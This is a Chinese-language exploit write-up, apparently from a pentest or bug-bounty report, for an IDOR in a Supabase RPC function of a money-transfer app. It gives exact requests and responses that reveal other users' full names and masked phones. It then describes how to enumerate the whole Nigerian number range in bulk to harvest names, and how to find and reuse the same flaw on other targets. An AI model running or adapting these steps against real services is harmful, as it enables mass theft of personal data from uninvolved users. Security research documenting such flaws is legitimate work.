# Supabase RPC lookup_transfer_recipient 跨用户 PII 枚举（IDOR）

## 前置条件
1. 任意自注册的 authenticated 用户 access_token（GoTrue 密码登录自有账号获取；anon 被拒，所以必须有 JWT）。
2. 数据面 apikey：`sb_publishable_*`（公开 publishable key，前端 `/assets/*.js` grep `sb_publishable_|SUPABASE_URL` 可取，本靶在 chunk JS 内明文）。
3. 目标用户的注册手机号，本地格式 `0[789][0-9]{9}`（尼日利亚号段，空间约 3×10^9 可枚举；每号一个请求即可判注册与否）。

## 复现步骤
### ① 拿 authenticated JWT
POST https://<proj-ref>.supabase.co/auth/v1/token?grant_type=password
apikey: sb_publishable_<key>
Content-Type: application/json

{"email":"<自有账号A>","password":"<口令>"}
→ HTTP 200，取 access_token（user.id=A）

### ② 核心一发：用 A 的 JWT 查 B（另一用户）的手机号
POST https://<proj-ref>.supabase.co/rest/v1/rpc/lookup_transfer_recipient
apikey: sb_publishable_<key>
Authorization: Bearer <账号A access_token>
Content-Type: application/json

{"_phone":"080388900742"}
→ HTTP 200 [{"full_name":"ROLLBACKTEST_MARK","phone_masked":"0803•••742"}]
= 返回了不属于调用者的用户真实姓名+掩码手机 ⇒ 越权成立

### ③ 阴性对照（证明②的数据确实来自目标号码的账户记录）
POST /rest/v1/rpc/lookup_transfer_recipient  {"_phone":"08012345678"}
→ HTTP 400 {"code":"P0001","message":"No Card2Cash account uses this number"}
= 未注册号码不返回数据 ⇒ ② 的回显来自 B 的账户，非固定回显/假象

### 附加对照（函数行为边界）
- 查自己的号码 → HTTP 400 P0001 "You cannot send money to yourself"（函数只挡自转账，不挡查他人）
- 无 JWT（仅 apikey）→ HTTP 401 {"code":"42501","message":"permission denied for function lookup_transfer_recipient"}（anon 收紧、authenticated 不校验归属 = 典型 RPC 级 IDOR）

## 判据
- 200 + 他人 full_name/phone_masked ⇒ IDOR/跨用户 PII 泄露成立；
- 400 P0001 "No Card2Cash account uses this number" ⇒ 号码未注册（同时构成注册状态 oracle：200=已注册，400=未注册）。

## 批量枚举
对 0[789][0-9]{9} 号段逐号 POST；200 收姓名+掩码，400 跳过。注意限速与样本留存；掩码手机可反推首尾段辅助关联。

## 定位同类入口（换靶复用）
1. 前端 chunk JS grep `sb_publishable_|SUPABASE_URL` 拿数据面域名+key；
2. grep `\.rpc\(` 提取全部 RPC 名（本靶在 assets/wallet.transfer-*.js 中可见 `l.rpc(`lookup_transfer_recipient`,{_phone:A})`，返回取 `full_name/phone_masked`）；
3. 自注册普通用户拿 JWT 后逐个 RPC 探，凡"按手机号/邮箱等可枚举键查用户资料"且无归属校验的，都是同类 IDOR。

## 失败常见原因
- 401 42501：没带 `Authorization: Bearer <JWT>`，只带 apikey 不够（函数对 anon 拒绝）；
- 400 22P02/格式错：`_phone` 要本地格式 `0XXXXXXXXXX`，不要 `+234` 前缀或空格横线；
- "You cannot send money to yourself"：查的是自己的号，换他人号码/字典号；
- 404（函数不存在）：RPC 名或 project-ref 不对，先 GET /rest/v1/ 看 OpenAPI 里函数签名确认；
- 返回空数组：号码未注册，换号再试（对照③语义）。